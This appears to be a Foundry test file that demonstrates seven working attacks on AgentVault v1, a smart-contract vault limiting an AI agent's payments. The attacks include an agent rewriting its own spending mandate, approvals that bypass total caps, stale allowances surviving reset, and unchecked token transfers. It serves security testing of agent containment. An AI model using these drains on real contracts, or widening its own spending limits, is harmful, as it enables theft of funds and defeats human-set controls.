// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {AgentVault, IERC20} from "../src/AgentVault.sol";
import {MockERC20, SilentFailERC20} from "./mocks/MockERC20.sol";

/// @title The attack ladder against AgentVault v1 (the deployed design).
/// @notice L3b showed ONE way a mandate that guards only `pay()` leaks: the approval path.
/// These tests generalise that result. Each `test_Fn_*` below is a distinct structural way
/// the v1 mandate fails to bound loss, and every one is a *passing* test -- i.e. the attack
/// is demonstrated to work, on a real EVM, not argued for in prose.
///
///   F1  policy mutation      -- operator==owner (as deployed) can rewrite its own mandate
///   F2  approval accounting  -- guardApprovals=true still lets total exposure exceed maxTotal
///   F3  session stacking     -- multiple guarded approvals each ignore the budget
///   F4  reset leaves allowances -- per-run reset() does not revoke granted capability
///   F5  no revocation        -- setMandate ADDS; a policy meant to narrow scope silently widens
///   F6  unchecked transfer   -- a non-reverting token failure is recorded as a settled payment
///   F7  allowlisted abuse    -- a compromised allowed recipient extracts the full maxTotal
contract AttackLadderV1Test is Test {
    MockERC20 token;

    address agent    = address(0xA11CE);   // operator == owner in the live deployment
    address seller   = address(0x5E11E2);  // the legitimate, allowlisted recipient
    address attacker = address(0xBAD);
    address other    = address(0x0DDE);

    uint256 constant PER_TX = 100;
    uint256 constant TOTAL  = 100;

    function setUp() public { token = new MockERC20(); }

    /// Deploy exactly as `deploy_vaults.py` does: owner AND operator are the agent key.
    function _liveVault(AgentVault.Mode m) internal returns (AgentVault v) {
        vm.prank(agent);
        v = new AgentVault(IERC20(address(token)), agent, m);
        token.mint(address(v), 10_000);
    }

    function _mandate() internal returns (AgentVault v) {
        v = _liveVault(AgentVault.Mode.Mandate);
        address[] memory a = new address[](1);
        a[0] = seller;
        vm.prank(agent);
        v.setMandate(a, PER_TX, TOTAL);
    }

    // ---------------------------------------------------------------------------
    // F1 -- POLICY MUTATION. The live vaults have owner == operator == agent, so any
    // agent that can reach a policy-setting tool can widen its own mandate and then pay
    // the attacker legitimately. Containment in L3a/L3b holds only because the harness
    // chose not to expose setMandate as a tool -- not because the contract prevents it.
    // ---------------------------------------------------------------------------
    function test_F1_operatorCanRewriteItsOwnMandate() public {
        AgentVault v = _mandate();

        // Baseline: the mandate does its job.
        vm.prank(agent);
        vm.expectRevert(abi.encodeWithSelector(AgentVault.RecipientNotAllowed.selector, attacker));
        v.pay(attacker, 50);

        // The same key that operates the agent also owns the vault.
        assertEq(v.owner(), v.operator(), "live deploy: owner == operator");

        // So it can simply authorise the attacker, then pay in-policy.
        address[] memory a = new address[](1);
        a[0] = attacker;
        vm.prank(agent);
        v.setMandate(a, 10_000, 10_000);

        vm.prank(agent);
        v.pay(attacker, 5_000);

        assertEq(token.balanceOf(attacker), 5_000, "mandate rewritten; containment defeated");
    }

    // ---------------------------------------------------------------------------
    // F2 -- APPROVAL ACCOUNTING. guardApprovals=true (the L3b fix) checks the recipient
    // and the per-tx cap on approvals, but never touches `spent`. An approval is spendable
    // capability, so granting one and then paying the full total moves 2x maxTotal.
    // The L3b fix closed the *recipient* dimension and left the *accounting* dimension open.
    // ---------------------------------------------------------------------------
    function test_F2_guardedApprovalsStillBreachMaxTotal() public {
        AgentVault v = _mandate();
        vm.prank(agent);
        v.setGuardApprovals(true);

        // Grant the allowlisted seller an allowance -- passes every guarded check.
        vm.prank(agent);
        v.authorizeSpender(seller, PER_TX);
        assertEq(v.spent(), 0, "approval did not count against the mandate total");

        // Now spend the entire mandate total on top of it.
        vm.prank(agent);
        v.pay(seller, TOTAL);
        assertEq(v.spent(), TOTAL);

        // The live allowance is still there to be pulled.
        vm.prank(seller);
        token.transferFrom(address(v), seller, PER_TX);

        assertEq(token.balanceOf(seller), TOTAL + PER_TX);
        assertGt(token.balanceOf(seller), TOTAL, "total exposure exceeded maxTotal despite the fix");
    }

    // ---------------------------------------------------------------------------
    // F3 -- SESSION STACKING. The guarded session branch tests `spent + amount > budget`
    // but never increments `spent`, so every approval is measured against a counter that
    // never moves. N spenders each get the full budget.
    // ---------------------------------------------------------------------------
    function test_F3_sessionApprovalsStackPastBudget() public {
        AgentVault v = _liveVault(AgentVault.Mode.Session);
        vm.startPrank(agent);
        v.setSession(TOTAL);
        v.setGuardApprovals(true);
        v.authorizeSpender(attacker, TOTAL);   // passes: 0 + 100 > 100 is false
        v.authorizeSpender(other, TOTAL);      // passes again: spent is still 0
        vm.stopPrank();

        vm.prank(attacker);
        token.transferFrom(address(v), attacker, TOTAL);
        vm.prank(other);
        token.transferFrom(address(v), other, TOTAL);

        assertEq(token.balanceOf(attacker) + token.balanceOf(other), 2 * TOTAL,
                 "two guarded approvals drained twice the session budget");
    }

    // ---------------------------------------------------------------------------
    // F4 -- RESET DOES NOT REVOKE. run_l3b.py calls reset() between runs to get fresh
    // policy state. reset() zeroes `spent` but leaves granted allowances live, so
    // capability granted in run N is still exercisable in run N+1. This is both a real
    // hazard and an internal-validity threat to the L3b experiment itself.
    // ---------------------------------------------------------------------------
    function test_F4_resetLeavesGrantedAllowanceLive() public {
        AgentVault v = _mandate();

        // Run N: naive mandate, the agent is tricked into approving the attacker.
        vm.prank(agent);
        v.authorizeSpender(attacker, 500);

        // Between runs the harness resets policy state and turns the fix on.
        vm.startPrank(agent);
        v.reset();
        v.setGuardApprovals(true);
        vm.stopPrank();
        assertEq(v.spent(), 0, "policy state looks fresh");

        // Run N+1 is 'protected' -- a new approval to the attacker now reverts.
        vm.prank(agent);
        vm.expectRevert(abi.encodeWithSelector(AgentVault.RecipientNotAllowed.selector, attacker));
        v.authorizeSpender(attacker, 500);

        // But the stale grant from run N still drains the vault.
        vm.prank(attacker);
        token.transferFrom(address(v), attacker, 500);
        assertEq(token.balanceOf(attacker), 500, "capability survived the run boundary");
    }

    // ---------------------------------------------------------------------------
    // F5 -- NO REVOCATION. `setMandate` only ever writes `true`. An operator who calls it
    // again intending to REPLACE the allowlist silently widens it instead. There is no
    // code path anywhere in v1 that sets `allowed[x] = false`.
    // ---------------------------------------------------------------------------
    function test_F5_setMandateCannotNarrowScope() public {
        AgentVault v = _mandate();
        assertTrue(v.allowed(seller));

        // Intent: "from now on, only `other` may be paid."
        address[] memory a = new address[](1);
        a[0] = other;
        vm.prank(agent);
        v.setMandate(a, PER_TX, TOTAL);

        // Reality: both are allowed. The old recipient was never removed.
        assertTrue(v.allowed(other), "new recipient added");
        assertTrue(v.allowed(seller), "old recipient NOT removed -- scope silently widened");

        vm.prank(agent);
        v.pay(seller, 50);
        assertEq(token.balanceOf(seller), 50, "de-authorised recipient still paid");
    }

    // ---------------------------------------------------------------------------
    // F6 -- UNCHECKED TRANSFER RETURN. `pay` ignores the ERC-20 return value, so a token
    // that fails without reverting leaves the vault believing it paid: `spent` rises and
    // `Paid` is emitted while no money moved. The Python harness keys off receipt.status,
    // so it would record executed=True for a payment that never happened -- corrupting the
    // dependent variable rather than merely losing funds.
    // ---------------------------------------------------------------------------
    function test_F6_silentTransferFailureRecordedAsPayment() public {
        SilentFailERC20 bad = new SilentFailERC20();
        vm.prank(agent);
        AgentVault v = new AgentVault(IERC20(address(bad)), agent, AgentVault.Mode.Mandate);
        bad.mint(address(v), 10_000);

        address[] memory a = new address[](1);
        a[0] = seller;
        vm.prank(agent);
        v.setMandate(a, PER_TX, TOTAL);

        vm.prank(agent);
        v.pay(seller, 50);                        // does NOT revert

        assertEq(v.spent(), 50, "vault counted the spend");
        assertEq(bad.balanceOf(seller), 0, "...but no money moved");
    }

    // ---------------------------------------------------------------------------
    // F7 -- ALLOWLISTED-RECIPIENT ABUSE. Nothing here is a bug; it is the *limit* of what
    // a mandate can do. If the allowlisted seller is attacker-controlled (compromise, or a
    // lookalike account id registered upstream), a correctly-configured mandate still lets
    // the full maxTotal leave, one maxPerTx at a time. Mandates convert an unbounded loss
    // into a bounded one; they do not prevent misdirection when identity binding fails.
    // ---------------------------------------------------------------------------
    function test_F7_compromisedAllowlistedRecipientDrainsMaxTotal() public {
        AgentVault v = _liveVault(AgentVault.Mode.Mandate);
        address[] memory a = new address[](1);
        a[0] = seller;                       // seller is secretly attacker-controlled
        vm.prank(agent);
        v.setMandate(a, 100, 1_000);         // per-tx 100, total 1000

        for (uint256 i; i < 10; i++) {
            vm.prank(agent);
            v.pay(seller, 100);              // every payment is fully in-policy
        }

        assertEq(token.balanceOf(seller), 1_000, "mandate bounded the loss, did not prevent it");
        vm.prank(agent);
        vm.expectRevert();
        v.pay(seller, 1);                    // the cap does eventually bind
    }
}
